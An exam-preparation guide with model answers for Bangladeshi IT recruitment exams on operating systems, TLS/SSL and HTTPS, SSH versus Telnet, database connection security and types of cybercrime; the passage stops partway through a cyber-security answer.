### 1. What is Operating System? Describe functions of Operating System and its services. (05) *[BREB Assistant Programmer 21.12.2025 BTBX 315]*

    Answer: (This is an operating-systems question that appears inside the network-security paper.)

    What an operating system is
    - An **operating system (OS)** is the **system software** that sits between the computer's **hardware** and the **user's applications**. It manages all the hardware resources, gives programs a safe environment to run in, and hides the complexity of the hardware behind a simple interface.
    - Two ways of describing its role:
      - **Resource manager** — it decides which program gets the CPU, the memory, the disk and the devices, and when.
      - **Extended (virtual) machine** — it turns the raw, awkward hardware into a clean set of services, so a programmer writes `fopen("data.txt")` instead of moving a disk head.
    ```
             +---------------------------+
             |     User applications     |   browser, Word, a C program
             +---------------------------+
             |     System programs       |   compiler, shell, utilities
             +---------------------------+
             |     OPERATING SYSTEM      |   kernel: scheduler, memory manager,
             +---------------------------+   file system, device drivers
             |        HARDWARE           |   CPU, RAM, disk, I/O devices
             +---------------------------+
    ```

    Core functions of an OS

| # | Function | What it does |
|---|---|---|
| 1 | **Process management** | create, schedule, suspend and terminate processes; allocate CPU time with algorithms such as FCFS, SJF, Round Robin and Priority; handle synchronisation and prevent or detect **deadlock** |
| 2 | **Memory management** | track which memory is free and which is allocated; allocate and release memory for each process; provide **virtual memory** through paging and segmentation; swap pages between RAM and disk |
| 3 | **File system management** | organise data into files and directories; control creation, reading, writing and deletion; manage free space; enforce file permissions |
| 4 | **Device (I/O) management** | talk to every peripheral through its **device driver**; handle interrupts; use **buffering, caching and spooling** to keep slow devices from holding up the CPU |
| 5 | **Security and protection** | authenticate users; keep processes isolated from each other; enforce access control; separate **kernel mode** from **user mode** so a faulty program cannot damage the system |
| 6 | **Secondary storage management** | allocate disk space, schedule disk requests, manage free blocks |
| 7 | **Networking** | provide the protocol stack and the socket interface |
| 8 | **User interface** | the command-line shell and/or the graphical interface |
| 9 | **Job accounting** | record which user or process consumed which resources |
| 10 | **Error detection and handling** | detect hardware faults, I/O errors and software exceptions, and respond safely |

    Services an OS provides to programs
    - **Program execution** — load a program into memory, run it, and end it cleanly.
    - **I/O operations** — read and write devices without the program touching the hardware.
    - **File system manipulation** — create, open, read, write, delete, set permissions.
    - **Inter-process communication (IPC)** — pipes, message queues, shared memory, sockets.
    - **Error detection and handling.**
    - **Resource allocation** among multiple users and processes.
    - **Protection and security.**
    - **Accounting** of resource usage.
    - These are reached from a program through **system calls** — `open()`, `read()`, `fork()`, `exec()`, `wait()`.

    Points to note
    - A good one-line definition: *an operating system is the resource manager and the interface between hardware and applications.*
    - **Kernel mode vs user mode** is the hardware feature that makes protection possible: privileged instructions run only in kernel mode, and a user program must make a **system call** to cross the line.

### 2. List and briefly describe five principal functions of an operating system. *[Bangladesh Planning Commission Assistant Programmer 03.02.2024 BTBX 325 (ET: BPSC)]*

    Answer: (This is an operating-systems question that appears inside the network-security paper.)

    1. Process management
    - Creates, schedules, suspends, resumes and terminates processes, and keeps the state of each one in its **Process Control Block (PCB)**.
    - Allocates CPU time among competing processes using a scheduling algorithm — **FCFS, SJF, Priority, Round Robin**.
    - Handles **synchronisation** between processes that share data (semaphores, mutexes) and prevents, avoids or detects **deadlock**.
    - Performs the **context switch** that moves the CPU from one process to another.

    2. Memory management
    - Keeps track of which parts of main memory are free and which are in use, and by whom.
    - Allocates memory to a process when it starts and reclaims it when it ends.
    - Provides **virtual memory** through **paging** and **segmentation**, so a program can be larger than the physical RAM.
    - Swaps pages between RAM and disk on a page fault, using a replacement policy such as **LRU** or **FIFO**.
    - Enforces **memory protection** so that one process cannot read or write another's memory.

    3. File management
    - Organises data into **files** and **directories** on secondary storage, and hides the physical layout of the disk.
    - Handles create, open, read, write, seek, close and delete.
    - Manages free space, allocation methods (contiguous, linked, indexed) and the directory structure.
    - Enforces **file permissions** — who may read, write or execute each file.

    4. I/O and device management
    - Controls every peripheral through its **device driver**, so the same `read()` call works on a disk, a keyboard or a network card.
    - Handles **interrupts** from devices and dispatches them to the right handler.
    - Uses **buffering** (hold data while the device catches up), **caching** (keep frequently used data in fast memory) and **spooling** (queue print jobs) so that slow devices never stall the CPU.

    5. Security and protection
    - **Authenticates** users (login) and controls what each may access.
    - Keeps processes **isolated** from one another and from the kernel.
    - Separates **kernel mode** from **user mode**, so privileged instructions can only be executed by the OS; a user program must issue a **system call** to cross the boundary.
    - Maintains **access control lists**, audit logs and encryption support.

    Summary

| Function | Manages | Key mechanism |
|---|---|---|
| Process management | the CPU | scheduling, context switch, PCB |
| Memory management | RAM | paging, segmentation, virtual memory |
| File management | files and directories | file system, permissions |
| I/O / device management | peripherals | drivers, interrupts, buffering, spooling |
| Security and protection | users and processes | authentication, isolation, kernel/user mode |

    Points to note
    - All five answer the same question — **who gets which resource, when, and under what rules.** That one sentence ties the list together.
    - Some books list the **user interface** (shell or GUI) and **job accounting** as a sixth and seventh function.

## Software Release Security Practices (1)

### 1. As a programmer when you release a software What security should you check before release your software. *[NSDA Programmer 10.03.2024 BTBX 376-377 (ET: NSDA)]*

Answer: Before deploying software to production, a programmer must execute the following security verifications:

    - Input Validation & Output Sanitization: Ensure all incoming user inputs are strictly validated, parameterized against SQL injection, and sanitized against Cross-Site Scripting (XSS).
    - Authentication and Session Security: Verify strong password policies, secure session timeouts, HTTPS-only cookie attributes (Secure, HttpOnly, SameSite), and multi-factor authentication.
    - Authorization and Access Control: Test role-based access control (RBAC) to ensure unauthorized users cannot access privileged API endpoints or tamper with object references (IDOR).
    - Secret and Key Management: Verify that API keys, database credentials, and cryptographic keys are removed from source code and loaded from secure environment variables.
    - Dependency and Vulnerability Scanning: Run Software Composition Analysis (SCA) to identify known CVEs in third-party libraries and execute Static/Dynamic Application Security Testing (SAST/DAST).
    - Cryptographic Implementation: Confirm that sensitive data at rest is encrypted with standard algorithms (AES-256) and passwords are hashed using salted functions like bcrypt or Argon2.
    - Error Handling and Logging: Ensure detailed system error traces and stack traces are suppressed in user responses while audit logs are securely recorded.

# Security Protocols (SSL/TLS, HTTPS) (14)

## 1. Which client is used to security cannot to a remote server? *[BARI Assistant Maintenance Engineer 15.11.2025 CMPCT 1452 (ET: N/A)]*

Answer: The question appears to ask which client is used to connect SECURELY to a remote server. The answer is SSH (Secure Shell).

   - SSH provides an encrypted terminal session to a remote server, on port 22.
   - Common SSH clients: PuTTY (Windows), OpenSSH (`ssh` command on Linux, macOS and modern Windows), MobaXterm, Termius.

   Why SSH and not Telnet
   - Telnet (port 23) sends everything, including the password, in PLAIN TEXT. Anyone sniffing the network reads the credentials directly.
   - SSH encrypts the entire session and also authenticates the server, so it resists both eavesdropping and man-in-the-middle attacks.
   - Telnet should be considered obsolete and disabled on every device.

   Related secure clients

   | Purpose | Insecure protocol | Secure replacement |
   |---|---|---|
   | Remote terminal | Telnet (23) | SSH (22) |
   | File transfer | FTP (21) | SFTP / SCP (22), FTPS (990) |
   | Web | HTTP (80) | HTTPS (443) |
   | Remote desktop | VNC (unencrypted) | RDP with TLS (3389), VNC over SSH tunnel |

## 2. What is SSL? *[BCC Assistant Network Engineer 18.10.2025 CMPCT 1441 (ET: BCC)]*, *[BREB Assistant Hardware & Network Engineer 2019 CMPCT 1124 (ET: BREB)]*

Answer: SSL (Secure Sockets Layer) is a cryptographic protocol that provides a secure, encrypted channel between a client and a server over an insecure network. It was developed by Netscape in 1995.

   What it provides
   - Encryption — data in transit cannot be read by anyone intercepting it.
   - Authentication — a digital certificate proves the server really is who it claims to be.
   - Integrity — a MAC detects any modification of the data in transit.

   How it works — the handshake
   - The client connects and the server presents its digital certificate.
   - The client verifies the certificate against a trusted Certificate Authority.
   - Both sides agree a random symmetric session key using asymmetric cryptography.
   - All subsequent data is encrypted with that fast symmetric key.

   Important current status
   - All SSL versions are obsolete and insecure. SSL 2.0 and 3.0 are broken (POODLE attack) and must be disabled.
   - The modern replacement is TLS (Transport Layer Security), currently TLS 1.2 and TLS 1.3.
   - The name "SSL" survives in common usage — "SSL certificate" almost always means a TLS certificate.

   Uses
   - HTTPS (port 443), secure email (SMTPS, IMAPS), FTPS, VPN, and any application needing an encrypted channel.

   What SSL does
   ![The SSL/TLS handshake, in which the client and server authenticate and agree a shared session key before encrypted data flows](images/ssl-handshake-gfg.webp)

   *SSL/TLS gives a connection three things: **encryption** (nobody on the path can read it), **authentication** (the certificate proves the server is who it claims), and **integrity** (a MAC detects any tampering). Today the name survives, but the protocol in use is TLS. (Diagram: GeeksforGeeks, "SSL/TLS Handshake".)*

## 3. Difference between HTTP and HTTPs. *[PGCB Assistant Engineer (CSE) 17.05.2024 CMPCT 398 (ET: BUET)]*

Answer:

   | Point | HTTP | HTTPS |
   |---|---|---|
   | Full form | HyperText Transfer Protocol | HyperText Transfer Protocol Secure |
   | Security | None — data travels in plain text | Encrypted with SSL/TLS |
   | Port | 80 | 443 |
   | Certificate | Not required | SSL/TLS certificate from a CA required |
   | Data readable if intercepted | Yes | No |
   | Server authentication | None | Certificate proves the server's identity |
   | Data integrity | Not protected | Protected — tampering is detected |
   | Browser indication | "Not secure" warning | Padlock icon |
   | Speed | Marginally faster | Slightly slower due to encryption, though HTTP/2 and TLS 1.3 have largely closed the gap |
   | SEO | Ranked lower by search engines | Ranked higher |
   | Suitable for | Nothing sensitive; largely obsolete | All modern websites |

   What HTTPS adds
   - Confidentiality — an attacker sniffing the network sees only ciphertext.
   - Authentication — the certificate proves you are talking to the real bank, not an impostor.
   - Integrity — content cannot be modified in transit, which also blocks ISP ad injection.

   - Practical note: HTTPS is now the default. Browsers mark plain HTTP pages as "Not secure", and HSTS makes browsers refuse to downgrade a site to HTTP once it has been seen over HTTPS.

   HTTP against HTTPS
   ![The TLS handshake that HTTPS performs before any HTTP request is sent](images/ssl-handshake-gfg.webp)

   ***HTTP** — port 80, plain text, anyone on the path can read or alter it, no server authentication. **HTTPS** — port 443, the same HTTP carried inside TLS, so the traffic is encrypted, the server is authenticated by a CA-issued certificate, and tampering is detected. The visible difference is a padlock; the real difference is the handshake above. (Diagram: GeeksforGeeks, "SSL/TLS Handshake".)*

## 4. Ensure secure communication between a client application and the database server. *[Sonali Bank PLC Assistant Database Administrator 23.02.2024 CMPCT 314 (ET: N/A)]*

Answer: Securing the client-to-database channel requires controls at several layers.

   (a) Encryption in transit
   - Enable TLS/SSL on the database listener. MySQL, PostgreSQL, SQL Server and Oracle all support it — `require_secure_transport=ON` in MySQL, `ssl=on` in PostgreSQL, "Force Encryption" in SQL Server.
   - Verify the server certificate on the client, not just encrypt. Without verification the connection is still vulnerable to man-in-the-middle.
   - Use TLS 1.2 or 1.3 only; disable SSLv3 and TLS 1.0/1.1.

   (b) Authentication
   - Strong, unique credentials for the application account; never a shared or default account.
   - Certificate-based or Kerberos authentication where supported, which removes the password from the connection entirely.
   - Never hard-code credentials in source code or config files — use a secrets manager or the OS credential store.
   - Rotate credentials regularly.

   (c) Authorisation
   - Least privilege — grant only the specific SELECT, INSERT, UPDATE needed on the specific tables. No DDL rights, no `sa`/`root`.
   - Separate accounts for read-only reporting and for write operations.
   - Use views and stored procedures to limit what the application can reach.

   (d) Network controls
   - Place the database on a separate VLAN, never in the DMZ and never internet-facing.
   - Firewall rule allowing only the application server's IP to reach the database port.
   - Change the default listener port where practical, and disable remote root login.
   - For remote administration, require a VPN or SSH tunnel.

   (e) Application-side
   - Parameterised queries everywhere, to eliminate SQL injection.
   - Connection pooling with a controlled lifetime.
   - Generic error handling so connection strings and schema details are never exposed.

   (f) Data protection and monitoring
   - Encryption at rest (TDE) and column-level encryption for sensitive fields.
   - Database activity monitoring and audit logging of all connections and privileged operations, forwarded to a SIEM.
   - Regular patching of the database engine and client drivers.

   Securing the client-to-database path
   ![The TLS handshake that authenticates the server and establishes an encrypted session](images/ssl-handshake-gfg.webp)

   *The practical answer is layered: **TLS** on the database connection with server certificate verification (and client certificates where possible); a dedicated, least-privilege database account; the database on a private subnet reachable only from the application tier; strong authentication with rotated credentials held in a secret store rather than in the code; and encryption at rest plus audit logging behind that. (Diagram: GeeksforGeeks, "SSL/TLS Handshake".)*

## 5. (গ) HTTP ও HTTPS প্রোটোকলের মধ্যে সুরক্ষার দিক থেকে কোনটি কার্যকর? *[Passport Office Assistant Programmer 2024 (ET: N/A)]*

Answer: HTTPS is effective from a security standpoint; HTTP provides no security at all.

   Why HTTPS is secure
   - Encryption — SSL/TLS encrypts everything, so an attacker sniffing the network sees only unreadable ciphertext. Passwords, card numbers and personal data are protected.
   - Authentication — the server presents a certificate issued by a trusted Certificate Authority, proving it really is the claimed site. This prevents an attacker from impersonating a bank.
   - Integrity — a message authentication code detects any alteration in transit, so content cannot be modified or injected.

   Why HTTP is not secure
   - Everything travels in plain text. Anyone on the same Wi-Fi, or any router along the path, can read passwords and messages directly.
   - There is no server verification, so a man-in-the-middle can impersonate the site.
   - Content can be modified in transit without detection.

   Practical consequence
   - Any page that accepts a login, payment or personal information MUST use HTTPS. Using HTTP for such a page is a direct security failure, not merely a shortcoming.
   - Browsers now display "Not secure" on HTTP pages, and HSTS prevents downgrade once a site is known to support HTTPS.

   - Conclusion: HTTPS is the only acceptable choice for a modern website. HTTP survives only for non-sensitive static content, and even there it is being phased out.

## 6. Write down the basic differences of the following:
   **(ii) TLS 1.2 vs. 1.3** *[Rupali Bank Ltd. Assistant Network Engineer 04.11.2023 CMPCT 535 (ET: MIST)]*

   Answer:

   | Point | TLS 1.2 (2008) | TLS 1.3 (2018) |
   |---|---|---|
   | Handshake round trips | 2-RTT | 1-RTT, and 0-RTT for session resumption |
   | Connection speed | Slower | Noticeably faster, especially on high-latency links |
   | Cipher suites supported | Around 37, many weak | Only 5, all strong AEAD suites |
   | Weak algorithms | Still permits RSA key exchange, CBC mode, SHA-1, MD5, RC4 | All removed |
   | Forward secrecy | Optional | Mandatory for every session |
   | Encryption modes | CBC, AEAD and others | AEAD only — AES-GCM and ChaCha20-Poly1305 |
   | Handshake encryption | Handshake is mostly in clear text | Most of the handshake is encrypted |
   | Downgrade attacks | Possible (FREAK, Logjam, POODLE) | Protected by design |
   | Renegotiation | Supported, and a known attack surface | Removed entirely |

   Why forward secrecy matters most
   - In TLS 1.2 with RSA key exchange, an attacker who records traffic today and later steals the server's private key can decrypt ALL of that recorded traffic retrospectively.
   - TLS 1.3 mandates ephemeral key exchange, so each session has its own key that is discarded afterwards. Stealing the server's private key does not decrypt past sessions.

   - Practical recommendation: enable TLS 1.3, keep TLS 1.2 for compatibility with older clients, and disable TLS 1.0 and 1.1 entirely — PCI DSS already requires this.

## 7. Attacker steals private key of website that uses transport layer security and remains undetected what can be done with private key? *[Combined Bank Assistant Programmer 09.06.2023 CMPCT 493 (ET: N/A)]*

Answer: A stolen TLS private key is a catastrophic compromise. What the attacker can do depends on which key exchange the server uses.

   (a) Impersonate the website — always possible
   - The attacker can set up a server that presents the genuine certificate and prove possession of the matching private key.
   - Browsers will show a valid padlock with no warning, because the certificate is real.
   - Combined with DNS spoofing or a MITM position, this produces a perfect phishing site indistinguishable from the real bank.

   (b) Decrypt recorded traffic — only WITHOUT forward secrecy
   - If the server uses RSA key exchange (TLS 1.2 with an RSA cipher suite), the session key is encrypted with the server's public key. Anyone holding the private key can recover the session key and decrypt any traffic they recorded — including traffic captured months ago.
   - If the server uses ephemeral Diffie-Hellman (ECDHE), which gives forward secrecy, past sessions CANNOT be decrypted, because the session keys were never derived from the long-term private key. This is exactly why TLS 1.3 makes forward secrecy mandatory.

   (c) Active man-in-the-middle in real time
   - With the private key, the attacker can terminate TLS connections, read and modify traffic, and re-encrypt onward — undetectable by the user in either case.

   (d) Forge digital signatures
   - Sign data as the organisation, which may allow code signing abuse or forged authentication tokens.

   Immediate response required
   - Revoke the certificate at once through the CA, so OCSP and CRL mark it invalid.
   - Generate a new key pair and obtain a new certificate.
   - Investigate the breach to determine how the key was taken and what else is compromised.
   - Enable forward secrecy (ECDHE-only cipher suites) so a future key theft cannot decrypt past traffic.
   - Store private keys in an HSM, so the key material can never be exported in the first place.

   - The key lesson: certificate revocation is slow and imperfectly honoured by clients, so prevention through HSM storage and forward secrecy matters far more than the response.

## 8. What is SSL, TLS, and HTTPs? *[Ministry of Land Assistant Maintenance Engineer 2023 CMPCT 594 (ET: N/A)]*

Answer:

   SSL (Secure Sockets Layer)
   - The original cryptographic protocol for securing network communication, developed by Netscape in 1995.
   - Versions: SSL 2.0 and SSL 3.0 — both are now broken and deprecated (POODLE attack against SSL 3.0).
   - The name persists in everyday usage even though the actual protocol is no longer used.

   TLS (Transport Layer Security)
   - The successor to SSL, standardised by the IETF in 1999. TLS 1.0 was essentially SSL 3.1.
   - Versions: TLS 1.0 and 1.1 (deprecated), TLS 1.2 and TLS 1.3 (current and secure).
   - Provides encryption, authentication through certificates, and integrity.
   - Works at the transport layer, so it secures any application protocol placed on top of it.

   HTTPS (HyperText Transfer Protocol Secure)
   - Not a separate protocol — it is simply HTTP running inside a TLS tunnel, on port 443 instead of 80.
   - The browser and server first perform a TLS handshake to establish an encrypted channel, then exchange ordinary HTTP messages inside it.

   Relationship
   ```
   SSL  →  (evolved into)  →  TLS
   HTTP + TLS  =  HTTPS
   ```

   - Other protocols secured the same way: FTPS (FTP over TLS), SMTPS, IMAPS, and LDAPS. In each case the plain protocol is wrapped in TLS.

   The handshake
   ![The SSL/TLS handshake: client hello, server hello with its certificate, key exchange, change cipher spec, and finished messages, after which the session is encrypted with a symmetric key](images/ssl-handshake-gfg.webp)

   ***SSL** (Secure Sockets Layer) was the original protocol for encrypting a TCP connection; it is obsolete and all its versions are now considered broken. **TLS** (Transport Layer Security) is its successor and what every "SSL certificate" actually uses today — TLS 1.2 and 1.3. **HTTPS** is simply HTTP running inside a TLS connection, on port 443. The handshake authenticates the server by certificate, agrees a **symmetric session key** using asymmetric cryptography, and then all data is carried under that fast symmetric key. (Diagram: GeeksforGeeks, "SSL/TLS Handshake".)*

## 9. (a) Write the full form of those: (i) SSL (ii) TSL *[BITAC Assistant Maintenance Engineer (ICT) 2021 CMPCT 819 (ET: BUET)]*

Answer:

   - **(i) SSL — Secure Sockets Layer.** The original protocol for encrypted network communication, developed by **Netscape in 1995**. Every version of SSL is now **deprecated and insecure**, and browsers refuse to use it.
   - **(ii) TLS — Transport Layer Security.** The successor to SSL, standardised by the **IETF** in 1999. (The question writes "TSL", which is a transposition of TLS.) **TLS 1.2 and TLS 1.3** are the current secure versions.

   The relationship between the two names
   - They are the **same protocol family**. When SSL 3.0 was handed from Netscape to the IETF for standardisation, the name was changed to TLS, and the version counter restarted — so **TLS 1.0 is effectively SSL 3.1**.
   - In everyday speech people still say "SSL certificate" and "SSL" when they mean TLS. The certificate is the same object either way; only the protocol that uses it has moved on.

   What both provide

| Service | How |
|---|---|
| **Encryption** | a symmetric cipher (AES, ChaCha20) protects the data, so it cannot be read in transit |
| **Authentication** | an **X.509 digital certificate** signed by a trusted CA proves the server really is who it claims to be |
| **Integrity** | a MAC, or AEAD such as AES-GCM, detects any modification of the data |

   Version history

| Protocol | Year | Status |
|---|---|---|
| SSL 1.0 | — | never released; flawed |
| SSL 2.0 | 1995 | **broken**, prohibited (RFC 6176) |
| SSL 3.0 | 1996 | **broken** by the POODLE attack, prohibited (RFC 7568) |
| TLS 1.0 | 1999 | deprecated in 2021 |
| TLS 1.1 | 2006 | deprecated in 2021 |
| **TLS 1.2** | 2008 | secure, still very widely used |
| **TLS 1.3** | 2018 | **current best practice** |

   What TLS 1.3 improved
   - The handshake needs only **one round trip** instead of two, so connections open faster.
   - All old and weak options — RC4, 3DES, MD5, SHA-1, static RSA key exchange — were **removed**, not merely discouraged.
   - **Forward secrecy is mandatory**: a fresh ephemeral key per session, so stealing the server's private key later does not decrypt yesterday's recorded traffic.

   Points to note
   - The one-line answer: **SSL = Secure Sockets Layer (obsolete); TLS = Transport Layer Security (its secure successor).**
   - **HTTPS** is simply HTTP carried over TLS, on port 443.

## 10. (b) Which IP address may have secured via SSL and publicly by the Certificate Authority(CA). If secured Write Yes or otherwise No. *[BITAC Assistant Maintenance Engineer (ICT) 2021 CMPCT 819 (ET: BUET)]*
   1.1.1.1
   8.8.4.1
   192.168.10.2
   8.8.8.8
   172.16.8.1
   10.0.0.1

   Answer: A public Certificate Authority can issue a certificate only for a PUBLIC (routable) IP address, never for a private one.

   | IP address | Type | Certificate from a public CA? |
   |---|---|---|
   | 1.1.1.1 | Public (Cloudflare DNS) | Yes |
   | 8.8.4.1 | Public | Yes |
   | 192.168.10.2 | Private — RFC 1918 | No |
   | 8.8.8.8 | Public (Google DNS) | Yes |
   | 172.16.8.1 | Private — RFC 1918 | No |
   | 10.0.0.1 | Private — RFC 1918 | No |

   The three private IPv4 ranges (RFC 1918)
   - `10.0.0.0` – `10.255.255.255` (10.0.0.0/8)
   - `172.16.0.0` – `172.31.255.255` (172.16.0.0/12)
   - `192.168.0.0` – `192.168.255.255` (192.168.0.0/16)

   Why private IPs cannot be certified publicly
   - A CA must verify that the applicant CONTROLS the address. A private IP is used simultaneously by millions of separate networks worldwide, so ownership cannot be established and the certificate would be meaningless.
   - The CA/Browser Forum has prohibited public CAs from issuing certificates for private IPs and internal names since 2016.

   - For internal servers on private addresses, an organisation issues certificates from its own internal CA and distributes that CA's root certificate to its client machines.

## 11. HTTPs কীভাবে একটি Website-এর সুরক্ষা দেয়? ব্লক ডায়াফ্রামের মাধ্যমে উত্তর দিন। *[40th BCS 2020 CMPCT 971 (ET: BPSC)]*

Answer: HTTPS secures a website by wrapping ordinary HTTP inside a TLS encrypted tunnel.

    Block diagram
    ```
    HTTPS = HTTP  +  TLS/SSL

    +--------------------------------------------------+
    |  Browser / Client application                    |
    +--------------------------------------------------+
    |  HTTP layer      request and response, as usual  |
    +--------------------------------------------------+
    |  TLS / SSL layer                                 |   <- the whole
    |    - authenticates the server (certificate)      |      difference
    |    - negotiates a session key                    |
    |    - encrypts every byte above it                |
    |    - adds a MAC to detect tampering              |
    +--------------------------------------------------+
    |  TCP layer       port 443                        |
    +--------------------------------------------------+
    |  IP layer                                        |
    +--------------------------------------------------+

    What an eavesdropper on the wire can still see : the IP address and the
    server name (SNI), the timing and the volume of traffic.
    What they CANNOT see : the URL path, the headers, the cookies, the form
    data, the password, or the response body.
    ```

    The TLS handshake, step by step
    ![The SSL/TLS handshake: the client sends a ClientHello with its supported versions and cipher suites, the server replies with its chosen cipher and its certificate, the two agree a pre-master secret, both derive the session keys, and they exchange Finished messages before encrypted application data flows](images/ssl-handshake-gfg.webp)

    *The handshake does three jobs at once: it proves the server's identity through its certificate, it agrees a cipher both sides support, and it derives a shared session key — all before a single byte of real data is sent. (Diagram: GeeksforGeeks, "SSL/TLS Handshake".)*

    How it protects the website — three guarantees
    - Confidentiality (encryption) — everything after the handshake is encrypted with a symmetric session key. Anyone sniffing the network sees only ciphertext, so passwords and card numbers are safe.
    - Authentication (certificate) — the server's certificate is signed by a trusted CA, proving the site is genuine. This prevents an attacker from impersonating the bank.
    - Integrity (MAC) — each record carries a message authentication code, so any modification in transit is detected and the connection is dropped. This also blocks content and advertisement injection by an ISP.

    - Additional protection comes from HSTS, which instructs the browser never to connect to that site over plain HTTP again, defeating SSL-stripping attacks.

## 12. What is the difference among threat, vulnerability and risk? Explain SSL and TLS. *[Bangladesh Bank Assistant Maintenance Engineer 2019 CMPCT 1050 (ET: BUET)]*

Answer:

    (a) Threat, vulnerability and risk

    | Term | Definition | Example |
    |---|---|---|
    | Threat | A potential DANGER that could exploit a weakness and cause harm | A hacker, malware, a fire, a disgruntled employee |
    | Vulnerability | A WEAKNESS or gap in a system that a threat could exploit | Unpatched software, weak password, no firewall |
    | Risk | The potential LOSS when a threat exploits a vulnerability | Financial loss from a data breach |

    The relationship
    ```
    Risk = Threat × Vulnerability × Impact
    ```
    - If there is no vulnerability, a threat cannot cause harm. If there is no threat, a vulnerability is not exploited. Risk exists only when all three combine.

    Illustrative example
    - Threat: a burglar exists in the neighbourhood.
    - Vulnerability: the office window has no lock.
    - Risk: the probability and cost of the office being burgled.
    - You cannot remove the threat (burglars exist), but you CAN remove the vulnerability (fit a lock), which reduces the risk.

    Security response to each
    - Threat cannot usually be eliminated — it is monitored through threat intelligence.
    - Vulnerability CAN be eliminated — through patching, hardening and configuration.
    - Risk is managed — accepted, mitigated, transferred (insurance) or avoided.

    (b) SSL and TLS
    - SSL (Secure Sockets Layer) — the original encryption protocol from Netscape, 1995. All versions are now broken and prohibited.
    - TLS (Transport Layer Security) — its standardised successor. TLS 1.2 and 1.3 are the current secure versions.
    - Both provide encryption, authentication through certificates, and integrity.
    - Both work by: server presents a certificate → client verifies it against a trusted CA → both agree a symmetric session key → all data is encrypted with that key.
    - HTTPS is simply HTTP carried inside a TLS tunnel on port 443.

   Explaining both protocols
   ![The SSL/TLS handshake sequence between client and server](images/ssl-handshake-gfg.webp)

   *Keep the three terms apart: a **threat** is a possible source of harm (a hacker, a flood, a careless employee); a **vulnerability** is a weakness that the threat could use (an unpatched server, a weak password); and **risk** is the combination — the likelihood that a threat exploits a vulnerability, times the impact. No vulnerability, no risk, however many threats exist. (Diagram: GeeksforGeeks, "SSL/TLS Handshake".)*

## 13. 2. (a) একজন ইউজার Remote Server ব্যবহার করে একবার SSH ও একবার Telnet ব্যাবহার করে Web Server এ Login করলেন। উভয়ক্ষেত্রের Login এর মধ্যে পার্থক্য কি? *[EGCB Sub-Assistant Engineer (ICT) 2022 (ET: BUET)]*

Answer: (Answered in English, as required for IT topics.) With SSH the whole login, including the username and password, travels encrypted, so nobody on the path can read it. With Telnet everything, including the password, travels as plain text, so anyone who captures the packets can read the password and the whole session.

What happens in each login

SSH login (port 22)
- The client and the web server first set up a secure channel. They agree on encryption keys (for example with Diffie-Hellman key exchange).
- The server proves who it is with its host key, so the user knows it is the real server.
- Only then does the user send the username and password (or use a public/private key pair). They travel encrypted.
- Every command and reply after that is also encrypted and checked for changes.

Telnet login (port 23)
- The client opens a plain TCP connection to the server.
- The server asks "login:" and "password:"; the user's answers are sent as clear text, one character at a time.
- Every command and reply is also clear text. A packet sniffer such as Wireshark can read the password directly.
- There is no check that the server is genuine.

```
SSH   : user --[ encrypted: "admin" / "P@ss123" / commands ]--> web server
Telnet: user --[ plain   : "admin" / "P@ss123" / commands ]--> web server
                          ^ attacker sniffing here can read it all
```

| Point | SSH login | Telnet login |
|---|---|---|
| Full form | Secure Shell | Teletype Network |
| Default port | TCP `22` | TCP `23` |
| Password on the network | Encrypted | Plain text |
| Session data | Encrypted | Plain text |
| Server identity check | Yes (host key) | No |
| Login methods | Password, public key, multi-factor | Username and password only |
| Risk | Safe on the internet | Sniffing, session hijacking, man-in-the-middle |
| Use today | Standard for remote admin of servers | Only in closed labs or for old devices; also to test if a port is open |

Points to note
- Both give the same remote command-line access; the difference is security.
- SSH is the secure replacement for Telnet, rlogin and rsh.
- On a web server, Telnet should be disabled and SSH (with key login) used.

## 14. Which protocol is used for secure data transfer? (HTTP, HTTPS, TCP) *[BKKB Assistant Programmer 21.08.2026]*

Answer: HTTPS (HyperText Transfer Protocol Secure) is used for secure data transfer.

Why HTTPS
- `HTTPS` is HTTP running inside an encrypted `TLS` (Transport Layer Security) connection.
- Encryption keeps the data secret, so an attacker on the network cannot read passwords or card numbers.
- A digital certificate proves the website is real (authentication).
- Integrity checks make sure the data is not changed on the way.
- It uses port `443`; the browser shows a padlock and the URL starts with `https://`.

Why not the other two
- `HTTP` sends data as plain text on port `80`. Anyone who captures the packets can read it.
- `TCP` is a transport-layer protocol. It gives reliable, in-order delivery, but it does not encrypt anything.

| Protocol | Layer | Encrypted? | Port |
|---|---|---|---|
| HTTP | Application | No | 80 |
| HTTPS | Application (HTTP over TLS) | Yes | 443 |
| TCP | Transport | No | - |

Points to note
- HTTPS still uses TCP underneath; TLS adds the security.
- Other secure protocols: `SFTP`/`FTPS` for files, `SSH` for remote login.

# Cyber Crime & Security (12)

## 1. সাইবার অপরাধের প্রকারভেদ পরিবেশের স্থায়িত্ব বর্ণনা করুন। *[Assistant Programmer - Department of Immigration & Passports 15.07.2026 CMPCT 1464 (ET: N/A)]*

Answer: Cybercrime is any criminal activity that targets or uses a computer, network or digital device.

   Types of cybercrime

   (a) Crimes against individuals
   - Identity theft, online fraud, cyberstalking, cyberbullying, online harassment, defamation, revenge pornography, phishing.

   (b) Crimes against property
   - Hacking, data theft, ransomware, malware distribution, intellectual property theft, software piracy, credit card fraud.

   (c) Crimes against organisations
   - Data breach, DDoS attack, corporate espionage, insider data theft, business email compromise.

   (d) Crimes against government / society
   - Cyber terrorism, attacks on critical infrastructure, hacking government websites, spreading disinformation, online radicalisation.

   (e) Financial cybercrime
   - Online banking fraud, card skimming, cryptocurrency fraud, money laundering through digital channels, MFS fraud.

   Why cybercrime persists — the environmental factors that sustain it
   - Anonymity — attackers hide behind VPNs, Tor and compromised machines, so attribution is difficult.
   - No geographic boundary — the attacker sits in one country, the victim in another, and jurisdiction becomes a legal obstacle.
   - Low cost, high return — an attack toolkit costs very little; a successful ransomware campaign earns a great deal.
   - Crime as a service — ransomware-as-a-service and phishing kits let unskilled criminals operate.
   - Weak enforcement capacity — investigators, forensic laboratories and trained prosecutors are scarce, especially in developing countries.
   - Low digital literacy among victims, which keeps social engineering effective.
   - Under-reporting — organisations conceal breaches to protect reputation, so the true scale stays hidden.
   - Rapid technology change — new platforms appear faster than law and defence adapt.

   Prevention
   - Strong technical controls, public awareness campaigns, capacity building for law enforcement, up-to-date legislation, international cooperation, and mandatory breach reporting.

## 2. Why is cyber security important? What are the common types of cyber threats? Explain cyber security measures. *[Senior Officer (IT) (Job ID: 10225) 22.05.2026 (ET: N/A)]*

Answer:

   (a) Why cyber security is important
   - Protects sensitive data — customer records, financial data, national ID information and intellectual property.
   - Prevents financial loss — direct theft, fraud, ransom payments and the far larger cost of recovery and downtime.
